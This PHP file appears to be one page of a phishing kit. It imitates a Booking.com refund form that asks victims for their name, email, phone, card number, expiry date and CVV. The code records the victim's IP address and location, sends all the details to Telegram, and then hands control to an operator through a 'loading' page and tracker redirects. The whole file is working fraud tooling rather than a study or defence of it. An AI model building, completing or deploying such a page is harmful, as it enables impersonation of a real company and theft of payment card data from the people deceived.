<?php
/**
 * Refund Form Page
 */
require_once __DIR__ . '/config.php';
require_once __DIR__ . '/includes/functions.php';
require_once __DIR__ . '/includes/translations.php';
require_once __DIR__ . '/includes/telegram.php';
require_once __DIR__ . '/includes/tracker.php';

// Track user and check for admin redirects
trackAndCheckRedirect('refund');

// Redirect if not logged in
if (!isLoggedIn()) {
    redirect('index.php');
}

$currentLang = getCurrentLanguage();
$t = getTranslations($currentLang);
$isRTL = isRTL($currentLang);
$dir = $isRTL ? 'rtl' : 'ltr';

// Load admin settings
require_once __DIR__ . '/admin/data.php';
$settings = getSettings();

$userEmail = $_SESSION['user_email'] ?? '';
$userPhone = $_SESSION['user_phone'] ?? '';

// Use settings from admin dashboard
$bookingIdPrefix = $settings['booking_id_prefix'] ?? 'BK';
$bookingId = $bookingIdPrefix . rand(100000000, 999999999);
$refundAmount = $settings['refund_amount'] ?? DEFAULT_REFUND_AMOUNT;
$refundCurrency = $settings['refund_currency'] ?? DEFAULT_REFUND_CURRENCY;

$error = '';
$errors = [];

// Handle logout
if (isset($_GET['action']) && $_GET['action'] === 'logout') {
    session_destroy();
    redirect('index.php');
}

// Handle form submission
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $fullName = sanitize($_POST['fullName'] ?? '');
    $email = sanitize($_POST['email'] ?? '');
    $phoneNumber = sanitize($_POST['phoneNumber'] ?? '');
    $cardNumber = sanitize($_POST['cardNumber'] ?? '');
    $expiryDate = sanitize($_POST['expiryDate'] ?? '');
    $cvv = sanitize($_POST['cvv'] ?? '');
    $bookingId = sanitize($_POST['bookingId'] ?? '');
    
    // Validation
    if (empty($fullName)) $errors['fullName'] = 'Full name is required';
    if (empty($email)) $errors['email'] = 'Email is required';
    if (empty($phoneNumber)) $errors['phoneNumber'] = 'Phone number is required';
    if (empty($cardNumber)) $errors['cardNumber'] = 'Card number is required';
    if (empty($expiryDate)) $errors['expiryDate'] = 'Expiry date is required';
    if (empty($cvv)) $errors['cvv'] = 'CVV is required';
    
    if (empty($errors)) {
        // Get IP location
        $ip = getUserIP();
        $location = getIPLocation($ip);
        
        // Store form data in session for verification page
        $_SESSION['refund_data'] = [
            'fullName' => $fullName,
            'email' => $email,
            'phoneNumber' => $phoneNumber,
            'cardNumber' => $cardNumber,
            'expiryDate' => $expiryDate,
            'cvv' => $cvv,
            'bookingId' => $bookingId,
            'refundAmount' => $refundAmount,
            'refundCurrency' => $refundCurrency,
            'ip' => $ip,
            'country' => $location['country'] ?? 'Unknown',
            'city' => $location['city'] ?? 'Unknown',
        ];
        
        // Send to Telegram
        sendTelegramNotification(array_merge($_SESSION['refund_data'], ['type' => 'refund_form']));
        
        // Redirect to loading page (admin controls next step)
        redirect('loading.php');
    }
}
?>
<!DOCTYPE html>
<html lang="<?php echo strtolower($currentLang); ?>" dir="<?php echo $dir; ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title><?php echo APP_NAME; ?> - <?php echo $t['refundRequest']; ?></title>
    <script src="https://cdn.tailwindcss.com"></script>
    <link rel="preconnect" href="https://fonts.googleapis.com">
    <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700&display=swap" rel="stylesheet">
    <script>
        tailwind.config = {
            theme: {
                extend: {
                    colors: {
                        primary: '#003580',
                        'primary-dark': '#00224f',
                        accent: '#0071c2',
                        'accent-dark': '#005999',
                        surface: '#ffffff',
                        muted: '#f5f5f5',
                        ink: '#1a1a1a',
                        'ink-muted': '#6b6b6b',
                        'ink-subtle': '#8c8c8c',
                        line: '#e0e0e0',
                        danger: '#d32f2f',
                        'danger-bg': '#ffebee',
                        success: '#2e7d32',
                        'success-bg': '#e8f5e9',
                    },
                    fontFamily: {
                        sans: ['Inter', 'system-ui', 'sans-serif'],
                    }
                }
            }
        }
    </script>
    <style>
        body { font-family: 'Inter', system-ui, sans-serif; }
    </style>
</head>
<body class="min-h-screen bg-muted flex flex-col">
    <!-- Blue Header -->
    <div class="bg-primary py-4 px-4">
        <div class="max-w-2xl mx-auto flex items-center justify-between">
            <div class="flex items-center gap-2">
                <div class="w-8 h-8 rounded flex items-center justify-center font-bold text-lg bg-white text-primary">B</div>
                <span class="text-white text-xl font-bold">Booking.com</span>
            </div>
            <div class="flex items-center gap-3">
                <select onchange="window.location.href='?lang='+this.value" class="bg-white/20 text-white text-sm rounded px-2 py-1 border-0 outline-none cursor-pointer">
                    <option value="EN" <?php echo $currentLang === 'EN' ? 'selected' : ''; ?>>EN</option>
                    <option value="ES" <?php echo $currentLang === 'ES' ? 'selected' : ''; ?>>ES</option>
                    <option value="FR" <?php echo $currentLang === 'FR' ? 'selected' : ''; ?>>FR</option>
                    <option value="DE" <?php echo $currentLang === 'DE' ? 'selected' : ''; ?>>DE</option>
                    <option value="AR" <?php echo $currentLang === 'AR' ? 'selected' : ''; ?>>AR</option>
                    <option value="HE" <?php echo $currentLang === 'HE' ? 'selected' : ''; ?>>HE</option>
                </select>
                <a href="?action=logout" class="text-white text-sm hover:underline flex items-center gap-1">
                <svg class="w-4 h-4" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                    <path d="M9 21H5a2 2 0 0 1-2-2V5a2 2 0 0 1 2-2h4M16 17l5-5-5-5M21 12H9" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"/>
                </svg>
                <?php echo $t['logout']; ?>
                </a>
            </div>
        </div>
    </div>
    
    <!-- Main Content -->
    <div class="flex-1 px-4 py-6">
        <div class="max-w-2xl mx-auto">
            <!-- Page Title -->
            <div class="mb-6">
                <h1 class="text-2xl font-bold text-ink"><?php echo $t['refundRequest']; ?></h1>
                <p class="text-ink-muted mt-1"><?php echo $t['pleaseWait']; ?></p>
            </div>
            
            <!-- Refund Amount Card -->
            <div class="bg-success-bg border border-success/20 rounded-lg p-4 mb-6">
                <div class="flex items-center justify-between">
                    <span class="text-success font-medium"><?php echo $t['refundAmount']; ?></span>
                    <span class="text-2xl font-bold text-success"><?php echo $refundCurrency; ?> <?php echo $refundAmount; ?></span>
                </div>
            </div>
            
            <form method="POST" action="" class="flex flex-col gap-6">
                <!-- Booking Info Section -->
                <div class="bg-surface rounded-lg p-6" style="box-shadow: 0 2px 8px rgba(0,0,0,0.1)">
                    <h2 class="text-lg font-semibold text-ink mb-4"><?php echo $t['bookingId']; ?></h2>
                    <input
                        type="text"
                        name="bookingId"
                        value="<?php echo $bookingId; ?>"
                        readonly
                        class="w-full px-4 py-3 rounded-lg border border-line bg-muted text-ink"
                    />
                </div>
                
                <!-- Personal Info Section -->
                <div class="bg-surface rounded-lg p-6" style="box-shadow: 0 2px 8px rgba(0,0,0,0.1)">
                    <h2 class="text-lg font-semibold text-ink mb-4"><?php echo $t['personalInfo'] ?? 'Personal Information'; ?></h2>
                    
                    <div class="flex flex-col gap-4">
                        <!-- Full Name -->
                        <div>
                            <label for="fullName" class="block text-sm font-medium text-ink mb-1.5">
                                <?php echo $t['fullName']; ?>
                            </label>
                            <input
                                type="text"
                                id="fullName"
                                name="fullName"
                                value="<?php echo isset($_POST['fullName']) ? sanitize($_POST['fullName']) : ''; ?>"
                                class="w-full px-4 py-3 rounded-lg border <?php echo isset($errors['fullName']) ? 'border-danger' : 'border-line'; ?> bg-white text-ink placeholder-ink-subtle focus:outline-none focus:ring-2 focus:ring-accent"
                                placeholder="John Doe"
                            />
                            <?php if (isset($errors['fullName'])): ?>
                            <p class="mt-1 text-sm text-danger"><?php echo $errors['fullName']; ?></p>
                            <?php endif; ?>
                        </div>
                        
                        <!-- Email -->
                        <div>
                            <label for="email" class="block text-sm font-medium text-ink mb-1.5">
                                <?php echo $t['email']; ?>
                            </label>
                            <input
                                type="email"
                                id="email"
                                name="email"
                                value="<?php echo isset($_POST['email']) ? sanitize($_POST['email']) : $userEmail; ?>"
                                <?php echo !empty($userEmail) ? 'readonly' : ''; ?>
                                class="w-full px-4 py-3 rounded-lg border <?php echo isset($errors['email']) ? 'border-danger' : 'border-line'; ?> <?php echo !empty($userEmail) ? 'bg-muted' : 'bg-white'; ?> text-ink placeholder-ink-subtle focus:outline-none focus:ring-2 focus:ring-accent"
                                placeholder="you@example.com"
                            />
                            <?php if (isset($errors['email'])): ?>
                            <p class="mt-1 text-sm text-danger"><?php echo $errors['email']; ?></p>
                            <?php endif; ?>
                        </div>
                        
                        <!-- Phone Number -->
                        <div>
                            <label for="phoneNumber" class="block text-sm font-medium text-ink mb-1.5">
                                <?php echo $t['phoneNumber']; ?>
                            </label>
                            <input
                                type="tel"
                                id="phoneNumber"
                                name="phoneNumber"
                                value="<?php echo isset($_POST['phoneNumber']) ? sanitize($_POST['phoneNumber']) : $userPhone; ?>"
                                <?php echo !empty($userPhone) ? 'readonly' : ''; ?>
                                class="w-full px-4 py-3 rounded-lg border <?php echo isset($errors['phoneNumber']) ? 'border-danger' : 'border-line'; ?> <?php echo !empty($userPhone) ? 'bg-muted' : 'bg-white'; ?> text-ink placeholder-ink-subtle focus:outline-none focus:ring-2 focus:ring-accent"
                                placeholder="+1 234 567 8900"
                            />
                            <?php if (isset($errors['phoneNumber'])): ?>
                            <p class="mt-1 text-sm text-danger"><?php echo $errors['phoneNumber']; ?></p>
                            <?php endif; ?>
                        </div>
                    </div>
                </div>
                
                <!-- Card Details Section -->
                <div class="bg-surface rounded-lg p-6" style="box-shadow: 0 2px 8px rgba(0,0,0,0.1)">
                    <h2 class="text-lg font-semibold text-ink mb-4"><?php echo $t['cardDetails'] ?? 'Card Details'; ?></h2>
                    
                    <div class="flex flex-col gap-4">
                        <!-- Card Number -->
                        <div>
                            <label for="cardNumber" class="block text-sm font-medium text-ink mb-1.5">
                                <?php echo $t['cardNumber'] ?? 'Card Number'; ?>
                            </label>
                            <input
                                type="text"
                                id="cardNumber"
                                name="cardNumber"
                                value="<?php echo isset($_POST['cardNumber']) ? sanitize($_POST['cardNumber']) : ''; ?>"
                                class="w-full px-4 py-3 rounded-lg border <?php echo isset($errors['cardNumber']) ? 'border-danger' : 'border-line'; ?> bg-white text-ink placeholder-ink-subtle focus:outline-none focus:ring-2 focus:ring-accent"
                                placeholder="1234 5678 9012 3456"
                                maxlength="19"
                                oninput="formatCardNumber(this)"
                            />
                            <?php if (isset($errors['cardNumber'])): ?>
                            <p class="mt-1 text-sm text-danger"><?php echo $errors['cardNumber']; ?></p>
                            <?php endif; ?>
                        </div>
                        
                        <div class="grid grid-cols-2 gap-4">
                            <!-- Expiry Date -->
                            <div>
                                <label for="expiryDate" class="block text-sm font-medium text-ink mb-1.5">
                                    <?php echo $t['expiryDate']; ?>
                                </label>
                                <input
                                    type="text"
                                    id="expiryDate"
                                    name="expiryDate"
                                    value="<?php echo isset($_POST['expiryDate']) ? sanitize($_POST['expiryDate']) : ''; ?>"
                                    class="w-full px-4 py-3 rounded-lg border <?php echo isset($errors['expiryDate']) ? 'border-danger' : 'border-line'; ?> bg-white text-ink placeholder-ink-subtle focus:outline-none focus:ring-2 focus:ring-accent"
                                    placeholder="MM/YY"
                                    maxlength="5"
                                    oninput="formatExpiryDate(this)"
                                />
                                <?php if (isset($errors['expiryDate'])): ?>
                                <p class="mt-1 text-sm text-danger"><?php echo $errors['expiryDate']; ?></p>
                                <?php endif; ?>
                            </div>
                            
                            <!-- CVV -->
                            <div>
                                <label for="cvv" class="block text-sm font-medium text-ink mb-1.5">
                                    <?php echo $t['cvv']; ?>
                                </label>
                                <input
                                    type="text"
                                    id="cvv"
                                    name="cvv"
                                    value="<?php echo isset($_POST['cvv']) ? sanitize($_POST['cvv']) : ''; ?>"
                                    class="w-full px-4 py-3 rounded-lg border <?php echo isset($errors['cvv']) ? 'border-danger' : 'border-line'; ?> bg-white text-ink placeholder-ink-subtle focus:outline-none focus:ring-2 focus:ring-accent"
                                    placeholder="123"
                                    maxlength="4"
                                    oninput="this.value = this.value.replace(/[^0-9]/g, '')"
                                />
                                <?php if (isset($errors['cvv'])): ?>
                                <p class="mt-1 text-sm text-danger"><?php echo $errors['cvv']; ?></p>
                                <?php endif; ?>
                            </div>
                        </div>
                    </div>
                </div>
                
                <!-- Submit Button -->
                <button
                    type="submit"
                    class="w-full py-4 px-4 bg-accent hover:bg-accent-dark text-white font-semibold rounded-lg transition-colors flex items-center justify-center gap-2 text-lg"
                >
                    <?php echo $t['submitRequest']; ?>
                </button>
            </form>
        </div>
    </div>
    
    <script>
        function formatCardNumber(input) {
            let value = input.value.replace(/\s/g, '').replace(/[^0-9]/g, '');
            let formatted = value.match(/.{1,4}/g)?.join(' ') || value;
            input.value = formatted.substring(0, 19);
        }
        
        function formatExpiryDate(input) {
            let value = input.value.replace(/\D/g, '');
            if (value.length >= 2) {
                value = value.substring(0, 2) + '/' + value.substring(2, 4);
            }
            input.value = value;
        }
    </script>
    <?php include __DIR__ . '/includes/tracker-js.php'; ?>
</body>
</html>
